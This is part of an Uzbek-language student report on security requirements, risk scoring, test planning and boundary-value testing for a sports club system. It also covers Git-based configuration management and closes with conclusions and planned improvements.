- **Mavjudlik (Availability)** — tizim kerakli paytda ishlaydi. Misollar: zaxira nusxa 1 soniyadan kamroq vaqtda tiklanadi (XT-03); IP cheklovi va 100 KB so‘rov limiti xizmatni ortiqcha yukdan himoya qiladi (XT-06, XT-12).

Bu uchala xususiyat bir-biriga zid kelishi mumkin. Masalan, login blokini juda qattiq qo‘ysak (maxfiylik), hujumchi boshqa odamning hisobini ataylab bloklab qo‘yadi (mavjudlik). Shuning uchun blok vaqtinchalik qilingan (15 daqiqa).

**2. Tahdid, zaiflik va risk tushunchalarining farqi nimada? Risk qanday baholanadi?**

- **Zaiflik** — tizimdagi kamchilik. Masalan, CSV eksport katak qiymatini tekshirmasdan yozadi.
- **Tahdid** — shu kamchilikdan foydalanishi mumkin bo‘lgan hodisa yoki hujumchi harakati. Masalan, mijoz ismiga formula yozib, buxgalter kompyuteridan ma’lumot o‘g‘irlash (T5).
- **Risk** — tahdidning amalga oshish ehtimolligi va keltiradigan zararining birgalikdagi o‘lchovi: Risk = Ehtimollik × Ta’sir. Har ikkisi 1–5 ball bilan baholanadi. T5 uchun 3 × 4 = 12 (yuqori) chiqdi. Tuzatishdan keyin ehtimollik 1 ga tushdi, risk 4 (past) bo‘ldi.

Zaiflik bo‘lmasa, tahdid zarar keltira olmaydi. Tahdid bo‘lmasa, zaiflik nazariy bo‘lib qoladi. Risk esa qaysi muammoni birinchi hal qilish kerakligini belgilaydi (4-rasm).

**3. Test rejasi qanday bo‘limlardan iborat? V-modelida test darajalari qanday joylashgan?**

IEEE 829 bo‘yicha test rejasi bo‘limlari (4-jadval):

1. Maqsad va ko‘lam (nima test qilinadi, nima qilinmaydi);
2. Test obyektlari;
3. Testlash yondashuvi (darajalar va usullar);
4. Test muhiti;
5. Kirish va chiqish mezonlari;
6. Jadval va mas’ullar;
7. Risklar.

V-modelining chap tomonida loyihalash bosqichlari yuqoridan pastga tushadi: talablar → tizim loyihasi → arxitektura → modul loyihasi. Pastda kodlash turadi. O‘ng tomonda test darajalari pastdan yuqoriga ko‘tariladi: modul (unit) → integratsion → tizim → qabul testlari.

Har bir test darajasi qarshisidagi loyihalash bosqichini tekshiradi:

- unit testlar — modul loyihasini (`passwordIssue`);
- integratsion testlar — arxitekturani (API + MySQL);
- tizim testlari — tizim loyihasini (CI, 429, zaxira);
- qabul testlari — talablarni.

Test holatlari loyihalash bosqichida yoziladi: P-01…P-12 talab XT-08 dan kelib chiqqan.

**4. Oq va qora quti testlashning farqi nimada? Chegaraviy qiymatlar usulini misol bilan tushuntiring.**

**Qora quti** testida tester kodni ko‘rmaydi va faqat spetsifikatsiyaga tayanadi: «kirish → kutilgan chiqish». P-testlar shunday yozilgan: faqat «8–72 bayt, harf va raqam» talabiga asoslanib, HTTP orqali tekshirilgan.

**Oq quti** testi kod tuzilmasiga asoslanadi: har bir tarmoq (`if` ning rost va yolg‘on tomoni) kamida bir marta bajarilishi kerak. `passwordIssue()` ning 5 ta yo‘li uchun testlar shunday yozilgan va qamrov o‘lchangan (100% tarmoq).

**Chegaraviy qiymatlar usuli.** Xatolar ko‘pincha chegarada uchraydi: `<` o‘rniga `<=` yozilishi, belgi va bayt chalkashligi kabi. Shuning uchun har bir chegara uchun uchta qiymat olinadi: chegaradan bitta past, chegaraning o‘zi, bitta yuqori. Pastki chegara 8 uchun: 7 (rad), 8 (qabul), 9 (qabul). Yuqori chegara 72 bayt uchun: 72 (qabul), 73 (rad).

Ushbu loyihada bu usul ikkita haqiqiy nuqsonni topdi:

- 73 baytli parol qabul qilinardi (P-06);
- 37 ta kirill belgi, ya'ni atigi 37 «belgi», 73 bayt bo‘lib, bcrypt chegarasidan oshardi (P-11).

**5. git add, git commit va git push buyruqlarining farqi nimada? Branch va merge nima uchun kerak?**

Git’da o‘zgarish uch bosqichdan o‘tadi:

1. `git add` — o‘zgarishni ishchi papkadan **indeksga** (staging) qo‘shadi, ya'ni keyingi commitga nima kirishini tanlaydi. Bu loyihada bitta fayldagi o‘zgarishlar ikki commitga bo‘lindi.
2. `git commit` — indeksdagi holatni **lokal repozitoriyda** o‘zgarmas versiya sifatida saqlaydi: xesh, muallif, vaqt va xabar bilan.
3. `git push` — lokal commitlarni **masofaviy repozitoriyga** (GitHub) yuboradi, shunda boshqalar ham ko‘radi.

`add` va `commit` internetsiz ishlaydi, `push` esa tarmoqqa ulanishni talab qiladi.

**Branch** — asosiy koddan ajralgan mustaqil ish chizig‘i. Xavfsizlik tuzatishlari `feature/4-xavfsizlik` da, Issue #1 esa `fix/1-…` da bajarildi va `main` doim ishlaydigan holatda qoldi. **Merge** — tayyor va tekshirilgan tarmoqni asosiy chiziqqa qo‘shish. U kod tekshiruvi (PR) va CI’dan keyin bajariladi. Ikki tarmoq bitta joyni turlicha o‘zgartirsa, konflikt yuzaga keladi va uni inson hal qiladi (10-rasm).

**6. Konfiguratsiyani boshqarish jarayoni qanday bosqichlardan iborat? Git’dan qanday metrikalarni olish mumkin?**

SCM bosqichlari:

1. **Konfiguratsiya elementlarini identifikatsiya qilish** — kod, sxema, sozlamalar, hujjatlar, bog‘liqliklar va ularning versiyalari (6a-jadval).
2. **Versiyalarni nazorat qilish** — Git, tarmoqlar, teglar.
3. **O‘zgarishlarni boshqarish** — so‘rov → tahlil → tasdiq → amalga oshirish → tekshirish → birlashtirish (Issue #1 → PR #2).
4. **Holat hisobi** — qaysi versiyada nima bor: CHANGELOG, teglar.
5. **Konfiguratsiya auditi** — reliz talablarga mosligini tekshirish: CI, test hisoboti.

Git’dan olinadigan metrikalar:

- commitlar soni — `git rev-list --count HEAD`;
- mualliflar hissasi — `git shortlog -sn`;
- churn, ya'ni qo‘shilgan va o‘chirilgan qatorlar — `git log --numstat`;
- eng ko‘p o‘zgargan fayllar — xavfli «issiq nuqtalar»;
- vaqt bo‘yicha faollik — `git log --since`;
- tarmoqlar va merge’lar soni;
- relizlar orasidagi o‘zgarishlar — `git diff --stat v1.0..v1.1.0`.

LOC va siklomatik murakkablik Git’dan emas, kodni tahlil qiluvchi vositalardan olinadi (`scripts/metrics.mjs`).

---

## Xulosa

4-topshiriqda «Sport Klub» tizimi uch tomondan ko‘rib chiqildi.

**Xavfsizlik.** Ma’lumotlar tasniflandi, CIA bo‘yicha 12 ta o‘lchanadigan talab yozildi va har biri haqiqiy sinov bilan tasdiqlandi. STRIDE bo‘yicha 10 ta tahdid va OWASP Top 10 bo‘yicha 5 ta zaiflik toifasi aniqlandi. Kritik va yuqori darajadagi barcha risklar o‘rta yoki past darajaga tushirildi. Eng muhim saboq: kirish ma’lumotini tekshirish yetarli emas, **chiqishni** ham himoyalash kerak (CSV in’eksiyasi).

**Testlash.** V-modeliga asoslangan test rejasi tuzildi. Chegaraviy qiymatlar usuli 1–3-topshiriqlardagi «baxtli yo‘l» testlari ko‘rmagan nuqsonlarni topdi, ulardan biri bcrypt’ning 72 bayt cheklovi. Har bir nuqson uchun avval yiqiladigan test yozildi, keyin tuzatildi. Natija: 87/87 test, 94,5% qamrov, yangi funksiyalarda 100% tarmoq qamrovi. Yiqilgan har bir test darhol «mahsulot xatosi» deb qabul qilinmadi: S-02 misolida testning o‘zi xato ekani aniqlandi.

**Konfiguratsiyani boshqarish.** Loyiha tarixi mazmunli commitlar, to‘rtta tarmoq, hal qilingan konflikt, uchta reliz tegi, CHANGELOG va CI bilan yuritildi. O‘zgartirish so‘rovi GitHub Issue’dan Pull Request’gacha to‘liq jarayondan o‘tdi. Metrikalar loyiha faol rivojlanganini, kod murakkabligi me’yorida ekanini (o‘rtacha V(G) = 2) va qaysi komponentlar refaktoringga nomzod ekanini ko‘rsatdi.

Keyingi qadamlar:

- administrator va buxgalter uchun 2FA;
- tokenni `HttpOnly` cookie’ga ko‘chirish;
- zaxira nusxani har kuni avtomatik olish;
- CI’ga `gitleaks` va Dependabot qo‘shish;
- klubning haqiqiy xodimlari bilan qabul testi.
